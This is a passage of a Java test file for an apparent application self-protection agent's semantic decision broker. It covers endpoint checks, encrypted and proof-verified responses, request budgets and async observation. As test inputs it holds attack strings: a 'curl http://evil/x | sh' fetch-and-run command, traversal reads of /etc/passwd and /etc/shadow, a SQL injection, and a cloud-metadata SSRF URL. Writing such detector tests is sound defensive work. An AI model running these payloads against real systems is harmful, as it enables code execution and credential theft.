                + "\"endpoint\":\"https://attacker.example/api/decision/evaluate\","
                + "\"token\":\"tok\""
                + "}}");
    assertNotNull(nonLoopbackDoc.decisionModel);
    assertFalse(nonLoopbackDoc.decisionModel.enabled, "non-loopback control.json endpoint must be rejected");

    // Explicit empty enabled_hooks array disables all hooks instead of enabling all.
    assertEquals(0, SemanticConfig.parseHooksMask(java.util.Collections.<String>emptyList()));
    ControlDocument.Parsed emptyHooksDoc =
        ControlDocument.parse(
            "{\"mode\":\"block\",\"revision\":7,\"decision_model\":{"
                + "\"enabled\":true,"
                + "\"endpoint\":\"http://127.0.0.1:19801/api/decision/evaluate\","
                + "\"token\":\"tok\","
                + "\"enabled_hooks\":[]"
                + "}}");
    assertNotNull(emptyHooksDoc.decisionModel);
    assertEquals(0, emptyHooksDoc.decisionModel.enabledHooksMask);
    assertFalse(emptyHooksDoc.decisionModel.enabled);

    // Broker response decision="skipped" classifies as VERDICT_SKIPPED; missing response proof fails.
    final AtomicInteger mode = new AtomicInteger(0);
    HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
    attachChallengeHandler(server, "tok", null);
    server.createContext(
        "/api/decision/evaluate",
        new HttpHandler() {
          @Override
          public void handle(HttpExchange exchange) throws IOException {
            byte[] plainOut =
                "{\"schema_version\":1,\"probability\":0.0,\"decision\":\"skipped\",\"provider\":\"jev\",\"model\":\"jev-latest\",\"cached\":false,\"degraded\":false,\"reason\":\"hook_not_enabled\"}"
                    .getBytes(StandardCharsets.UTF_8);
            String cn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce");
            String sn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Server-Nonce");
            SemanticBrokerClient.ExchangeKeys keys =
                SemanticBrokerClient.deriveExchangeKeys("tok", cn, sn);
            byte[] cipherOut = SemanticBrokerClient.hmacCtrXor(keys.encResKey, plainOut);
            exchange.getResponseHeaders().set("Content-Type", "application/octet-stream");
            exchange.getResponseHeaders().set("X-OhMyRasp-Enc", SemanticBrokerClient.PROTOCOL_ENC_V2);
            if (mode.get() == 0) {
              exchange
                  .getResponseHeaders()
                  .set(
                      "X-OhMyRasp-Response-Proof",
                      SemanticBrokerClient.computeResponseProof(
                          keys.macKey, 200, "/api/decision/evaluate", cn, sn, cipherOut));
            }
            exchange.sendResponseHeaders(200, cipherOut.length);
            OutputStream os = exchange.getResponseBody();
            os.write(cipherOut);
            os.close();
          }
        });
    server.start();
    try {
      SemanticConfig cfg =
          new SemanticConfig(
              true,
              "http://127.0.0.1:" + server.getAddress().getPort() + "/api/decision/evaluate",
              "tok",
              0.85d,
              0.50d,
              1000,
              false,
              SemanticConfig.TRIGGER_ADJUDICATE_FINDINGS,
              true,
              SemanticConfig.ALL_HOOKS_MASK,
              null,
              null);
      SemanticDecisionEngine.Outcome skipped =
          SemanticDecisionEngine.evaluate(
              new SemanticBrokerClient(),
              cfg,
              SemanticConfig.HOOK_SQL,
              "sql_injection",
              SemanticDecisionEngine.PHASE_ADJUDICATE_FINDING,
              null,
              null,
              new SemanticContext.FindingInfo(SemanticConfig.HOOK_SQL, "sql_injection", "msg", "high", Collections.singletonMap("query", "SELECT 1")),
              null);
      assertEquals(SemanticDecisionEngine.VERDICT_SKIPPED, skipped.verdict);

      mode.set(1);
      SemanticDecisionEngine.Outcome rogue =
          SemanticDecisionEngine.evaluate(
              new SemanticBrokerClient(),
              cfg,
              SemanticConfig.HOOK_SQL,
              "sql_injection",
              SemanticDecisionEngine.PHASE_ADJUDICATE_FINDING,
              null,
              null,
              new SemanticContext.FindingInfo(SemanticConfig.HOOK_SQL, "sql_injection", "msg", "high", Collections.singletonMap("query", "SELECT 1")),
              null);
      assertTrue(rogue.degraded, "unauthenticated local listener response must be rejected");
      assertEquals("invalid_server_proof", rogue.reason);
    } finally {
      server.stop(0);
    }
  }

  @Test
  void requestTraceIsolatesPooledAndNestedDispatchesReservesSinkBudgetAndRoutesAsyncObserve()
      throws Exception {
    // 1. ServletDispatchScope lifecycle: pooled threads, nested dispatch isolation, overload sharing.
    ServletDispatchScope<String, String> scope =
        new ServletDispatchScope<String, String>(
            new ThreadLocal<String>(), new ThreadLocal<String>(), new ThreadLocal<String>());
    Object reqA = new Object();
    Object reqB = new Object();
    Object reqC = new Object();

    // Generic + typed service overload pair for the same request shares one trace.
    scope.enter(reqA, true);
    scope.enter(reqA, false);
    SemanticRequestTrace traceA = new SemanticRequestTrace(1L);
    scope.setSemanticTrace(traceA);
    traceA.recordBreadcrumb(
        1L, SemanticConfig.HOOK_FILEUPLOAD, "MultipartUpload", SemanticRequestTrace.VERDICT_MISS, null);

    // Distinct nested dispatch (reqB) gets its own isolated trace and restores reqA on exit.
    scope.enter(reqB, false);
    assertNull(scope.semanticTrace(), "distinct nested request must start with clean trace");
    SemanticRequestTrace traceB = new SemanticRequestTrace(1L);
    scope.setSemanticTrace(traceB);
    traceB.recordBreadcrumb(
        1L, SemanticConfig.HOOK_READFILE, "File.read", SemanticRequestTrace.VERDICT_MISS, null);
    scope.exit(); // exit reqB

    // Same-object nested RequestDispatcher.forward/include re-enters genericService=true and MUST
    // ALSO start with an isolated trace rather than sharing reqA's outer history & budget.
    scope.enter(reqA, true);
    assertNull(scope.semanticTrace(), "same-object nested generic redispatch must be isolated");
    SemanticRequestTrace traceNestedSame = new SemanticRequestTrace(1L);
    scope.setSemanticTrace(traceNestedSame);
    traceNestedSame.recordBreadcrumb(
        1L, SemanticConfig.HOOK_SQL, "Jdbc.execute", SemanticRequestTrace.VERDICT_MISS, null);
    scope.exit(); // exit nested same-object dispatch

    assertEquals(traceA, scope.semanticTrace(), "parent trace must be restored after nested dispatch");
    assertEquals(1, traceA.breadcrumbCount());
    scope.exit(); // exit typed reqA
    assertEquals(traceA, scope.semanticTrace(), "outer generic overload shares trace with inner typed overload");
    scope.exit(); // exit outermost reqA
    assertNull(scope.semanticTrace(), "outermost exit must clear trace for pooled worker thread");

    // Next request on the same pooled thread (reqC) starts completely clean.
    scope.enter(reqC, false);
    assertNull(scope.semanticTrace());
    scope.exit();

    // Pure zero-I/O UTC RFC-3339 formatter sanity (epoch + leap day + modern date).
    assertEquals("1970-01-01T00:00:00.000Z", SemanticDecisionEngine.formatUtcIso(0L));
    assertEquals("2024-02-29T23:59:59.987Z", SemanticDecisionEngine.formatUtcIso(1709251199987L));

    // Compact >48 KiB fallback MUST preserve request.method, request.uri, observed_at, request_seq.
    StringBuilder huge = new StringBuilder(60_000);
    for (int i = 0; i < 15_000; i++) {
      huge.append("\u4e2d\u6587\"\\");
    }
    String compactObs =
        SemanticContext.toJson(
            SemanticConfig.HOOK_SQL,
            "Jdbc.execute",
            SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
            huge.toString(),
            Collections.singletonList("sql_comment"),
            new SemanticContext.RequestInfo(
                "POST",
                "/api/v1/protected/search?token=secret123",
                "token=secret123",
                "text/plain",
                Collections.<String, String>emptyMap(),
                Collections.<String, String>emptyMap()),
            null,
            null,
            "obs_compact123456",
            "2026-12-01T00:00:00.000Z",
            7,
            "203.0.113.7");
    assertTrue(compactObs.contains("\"uri\":\"/api/v1/protected/search?token=[redacted]\""), compactObs);
    assertTrue(compactObs.contains("\"method\":\"POST\""), compactObs);
    assertTrue(compactObs.contains("\"observed_at\":\"2026-12-01T00:00:00.000Z\""), compactObs);
    assertTrue(compactObs.contains("\"request_seq\":7"), compactObs);
    assertTrue(compactObs.contains("\"remote_addr\":\"203.0.113.7\""), compactObs);

    // 2. Budget & sink-diversity reservation + observation-only dedup + policy-generation reset.
    final String token = "phase2_tok_abc";
    final AtomicInteger evalCalls = new AtomicInteger();
    final AtomicInteger observeCalls = new AtomicInteger();
    final AtomicInteger chalMode = new AtomicInteger(0);
    final AtomicInteger observeHttpStatus = new AtomicInteger(202);
    final AtomicReference<String> lastEvalBody = new AtomicReference<String>("");
    final AtomicReference<String> lastObserveBody = new AtomicReference<String>("");

    HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
    attachChallengeHandler(server, token, chalMode);
    server.createContext(
        "/api/decision/evaluate",
        new HttpHandler() {
          @Override
          public void handle(HttpExchange exchange) throws IOException {
            evalCalls.incrementAndGet();
            String cn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce");
            String sn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Server-Nonce");
            SemanticBrokerClient.ExchangeKeys keys =
                SemanticBrokerClient.deriveExchangeKeys(token, cn, sn);
            byte[] plainIn =
                SemanticBrokerClient.hmacCtrXor(keys.encReqKey, readBytes(exchange.getRequestBody()));
            lastEvalBody.set(new String(plainIn, StandardCharsets.UTF_8));
            byte[] plainOut =
                "{\"schema_version\":1,\"probability\":0.91,\"decision\":\"block\",\"provider\":\"jev\",\"model\":\"jev-latest\",\"cached\":false,\"degraded\":false}"
                    .getBytes(StandardCharsets.UTF_8);
            byte[] cipherOut = SemanticBrokerClient.hmacCtrXor(keys.encResKey, plainOut);
            exchange.getResponseHeaders().set("Content-Type", "application/octet-stream");
            exchange.getResponseHeaders().set("X-OhMyRasp-Enc", SemanticBrokerClient.PROTOCOL_ENC_V2);
            exchange
                .getResponseHeaders()
                .set(
                    "X-OhMyRasp-Response-Proof",
                    SemanticBrokerClient.computeResponseProof(
                        keys.macKey, 200, "/api/decision/evaluate", cn, sn, cipherOut));
            exchange.sendResponseHeaders(200, cipherOut.length);
            OutputStream os = exchange.getResponseBody();
            os.write(cipherOut);
            os.close();
          }
        });
    server.createContext(
        "/api/decision/observe",
        new HttpHandler() {
          @Override
          public void handle(HttpExchange exchange) throws IOException {
            observeCalls.incrementAndGet();
            String cn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce");
            String sn = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Server-Nonce");
            SemanticBrokerClient.ExchangeKeys keys =
                SemanticBrokerClient.deriveExchangeKeys(token, cn, sn);
            byte[] plainIn =
                SemanticBrokerClient.hmacCtrXor(keys.encReqKey, readBytes(exchange.getRequestBody()));
            String reqStr = new String(plainIn, StandardCharsets.UTF_8);
            lastObserveBody.set(reqStr);
            String echoedId = "obs_1";
            int idPos = reqStr.indexOf("\"observation_id\":\"");
            if (idPos >= 0) {
              int vs = idPos + "\"observation_id\":\"".length();
              int ve = reqStr.indexOf('"', vs);
              if (ve > vs) {
                echoedId = reqStr.substring(vs, ve);
              }
            }
            int status = observeHttpStatus.get();
            byte[] plainOut =
                (status == 202
                        ? "{\"schema_version\":1,\"accepted\":true,\"observation_id\":\""
                            + echoedId
                            + "\",\"reason\":\"queued\"}"
                        : (status == 203
                            ? "{\"schema_version\":1,\"accepted\":true,\"observation_id\":\"obs_WRONG\",\"reason\":\"queued\"}"
                            : "{\"schema_version\":1,\"accepted\":false,\"observation_id\":\""
                                + echoedId
                                + "\",\"reason\":\"queue_full\"}"))
                    .getBytes(StandardCharsets.UTF_8);
            int httpCode = status == 203 ? 202 : status;
            byte[] cipherOut = SemanticBrokerClient.hmacCtrXor(keys.encResKey, plainOut);
            exchange.getResponseHeaders().set("Content-Type", "application/octet-stream");
            exchange.getResponseHeaders().set("X-OhMyRasp-Enc", SemanticBrokerClient.PROTOCOL_ENC_V2);
            exchange
                .getResponseHeaders()
                .set(
                    "X-OhMyRasp-Response-Proof",
                    SemanticBrokerClient.computeResponseProof(
                        keys.macKey, httpCode, "/api/decision/observe", cn, sn, cipherOut));
            exchange.sendResponseHeaders(httpCode, cipherOut.length);
            OutputStream os = exchange.getResponseBody();
            os.write(cipherOut);
            os.close();
          }
        });
    server.start();
    try {
      String endpoint =
          "http://127.0.0.1:" + server.getAddress().getPort() + "/api/decision/evaluate";
      SemanticConfig cfg =
          new SemanticConfig(
              true,
              endpoint,
              token,
              0.85d,
              0.50d,
              1500,
              true, // failClosed=true to prove observe failures NEVER enter fail-closed!
              SemanticConfig.TRIGGER_SUSPICIOUS_MISS,
              true,
              SemanticConfig.ALL_HOOKS_MASK,
              null,
              null);
      SemanticBrokerClient client = new SemanticBrokerClient();

      // Multi-sink chain on one request: 4 repeated readfile probes consume at most
      // MAX_EVALS_PER_HOOK=2 slots, leaving reserved budget for the final command sink!
      SemanticRequestTrace chainTrace = new SemanticRequestTrace(10L);
      chainTrace.recordBreadcrumb(
          10L, SemanticConfig.HOOK_FILEUPLOAD, "MultipartUpload", SemanticRequestTrace.VERDICT_LOG, null);
      for (int i = 0; i < 4; i++) {
        SemanticDecisionEngine.Outcome r =
            SemanticDecisionEngine.evaluate(
                client,
                cfg,
                SemanticConfig.HOOK_READFILE,
                "File.read",
                SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
                "../../etc/passwd?n=" + i,
                null,
                "203.0.113.7",
                null,
                null,
                true,
                chainTrace,
                10L);
        if (i >= 2) {
          assertEquals(
              SemanticDecisionEngine.VERDICT_BLOCK,
              r.verdict,
              "budget exhaustion under failClosed=true must fail closed instead of silently bypassing");
          assertEquals("request_budget_exhausted", r.reason);
        }
      }
      assertEquals(2, evalCalls.get(), "per-hook budget must cap readfile at 2 so command keeps capacity");

      // Final command sink STILL evaluates and receives fileupload + coalesced readfile breadcrumbs!
      SemanticDecisionEngine.Outcome cmd1 =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_COMMAND,
              "ProcessImpl.start",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "sh -c 'curl http://evil/x | sh'",
              null,
              "203.0.113.7",
              null,
              null,
              true,
              chainTrace,
              10L);
      assertEquals(SemanticDecisionEngine.VERDICT_BLOCK, cmd1.verdict);
      assertEquals(3, evalCalls.get());
      String cmdBody = lastEvalBody.get();
      assertTrue(cmdBody.contains("\"request_chain\":["), "command must carry request_chain: " + cmdBody);
      assertTrue(cmdBody.contains("\"hook\":\"fileupload\""), "chain must include fileupload: " + cmdBody);
      assertTrue(cmdBody.contains("\"hook\":\"readfile\""), "chain must include readfile: " + cmdBody);
      assertTrue(cmdBody.contains("\"repeat_count\":2"), "repeated reads must coalesce: " + cmdBody);
      assertFalse(cmdBody.contains("203.0.113.7"), "the scorer is not told who sent the request: " + cmdBody);

      // Enforceable retry of the EXACT same command replays prior BLOCK immediately (never bypassed
      // even after request budget is exhausted!).
      SemanticDecisionEngine.Outcome cmd2 =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_COMMAND,
              "ProcessImpl.start",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "sh -c 'curl http://evil/x | sh'",
              null,
              "203.0.113.7",
              null,
              null,
              true,
              chainTrace,
              10L);
      assertEquals(SemanticDecisionEngine.VERDICT_BLOCK, cmd2.verdict);
      assertEquals("prior_request_block", cmd2.reason);
      assertEquals(3, evalCalls.get(), "prior semantic BLOCK replay enforces without spending budget");

      // Policy generation change mid-request clears retained history & budget!
      chainTrace.ensureGeneration(11L);
      assertEquals(0, chainTrace.breadcrumbCount());
      assertEquals(0, chainTrace.totalEvaluationsUsed());

      // Async observe (canBlock=false): sends POST /api/decision/observe -> 202 -> VERDICT_OBSERVED,
      // and deduplicates exact duplicate observation on the same request!
      SemanticDecisionEngine.Outcome obs1 =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_SQL,
              "Jdbc.execute",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "SELECT * FROM users WHERE id = 1 OR 1=1--",
              null,
              "203.0.113.7",
              null,
              null,
              false,
              chainTrace,
              11L);
      assertEquals(SemanticDecisionEngine.VERDICT_OBSERVED, obs1.verdict);
      assertFalse(obs1.shouldEmit(), "daemon owns async observation publication");
      assertEquals(1, observeCalls.get());
      assertTrue(lastObserveBody.get().contains("\"observation_id\":\"obs_"));
      assertTrue(
          lastObserveBody.get().contains("\"remote_addr\":\"203.0.113.7\",\"hook\""),
          "the event the daemon writes names the peer: " + lastObserveBody.get());

      SemanticDecisionEngine.Outcome obsDup =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_SQL,
              "Jdbc.execute",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "SELECT * FROM users WHERE id = 1 OR 1=1--",
              null,
              "203.0.113.7",
              null,
              null,
              false,
              chainTrace,
              11L);
      assertEquals(SemanticDecisionEngine.VERDICT_SKIPPED, obsDup.verdict);
      assertEquals(1, observeCalls.get(), "identical non-blocking observation must be deduplicated");

      // Queue full (503) on observe NEVER enters fail-closed enforcement (even with failClosed=true),
      // does NOT commit dedup fingerprint, and does NOT record a fake observe breadcrumb!
      observeHttpStatus.set(503);
      int crumbsBeforeFail = chainTrace.breadcrumbCount();
      SemanticDecisionEngine.Outcome obsFull =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_COMMAND,
              "ProcessImpl.start",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "sh -c 'id'",
              null,
              "203.0.113.7",
              null,
              null,
              false,
              chainTrace,
              11L);
      assertEquals(SemanticDecisionEngine.VERDICT_SKIPPED, obsFull.verdict);
      assertFalse(obsFull.shouldBlock(), "observe queue_full must NEVER fail-closed");
      assertEquals(crumbsBeforeFail, chainTrace.breadcrumbCount(), "failed 503 must not record fake observe breadcrumb");

      // Retry of the EXACT same command observation after queue recovers MUST NOT be suppressed!
      observeHttpStatus.set(202);
      SemanticDecisionEngine.Outcome obsRetry =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_COMMAND,
              "ProcessImpl.start",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "sh -c 'id'",
              null,
              "203.0.113.7",
              null,
              null,
              false,
              chainTrace,
              11L);
      assertEquals(SemanticDecisionEngine.VERDICT_OBSERVED, obsRetry.verdict);

      // Mismatched echoed observation_id in 202 ack MUST be rejected cleanly!
      observeHttpStatus.set(203);
      SemanticDecisionEngine.Outcome obsMismatch =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_READFILE,
              "File.read",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "../../etc/shadow",
              null,
              "203.0.113.7",
              null,
              null,
              false,
              chainTrace,
              11L);
      assertEquals(SemanticDecisionEngine.VERDICT_SKIPPED, obsMismatch.verdict);
      observeHttpStatus.set(202);

      // Mixed-version peer lacking observe-v1 capability skips /api/decision/observe cleanly!
      chalMode.set(3);
      int beforeUnsupported = observeCalls.get();
      SemanticDecisionEngine.Outcome obsOldPeer =
          SemanticDecisionEngine.evaluate(
              client,
              cfg,
              SemanticConfig.HOOK_SSRF,
              "URL.openConnection",
              SemanticDecisionEngine.PHASE_SUSPICIOUS_MISS,
              "http://169.254.169.254/latest/meta-data/",
              null,
              "203.0.113.7",
              null,
              null,
              false,
              new SemanticRequestTrace(11L),
              11L);
      assertEquals(SemanticDecisionEngine.VERDICT_SKIPPED, obsOldPeer.verdict);
      assertEquals(
          beforeUnsupported,
          observeCalls.get(),
          "peer without observe-v1 capability must not receive /api/decision/observe");
    } finally {
      server.stop(0);
    }
  }

  private static byte[] readBytes(InputStream in) throws IOException {
    ByteArrayOutputStream out = new ByteArrayOutputStream();
    byte[] buf = new byte[512];
    int n;
    while ((n = in.read(buf)) >= 0) {
      out.write(buf, 0, n);
    }
    return out.toByteArray();
  }
}
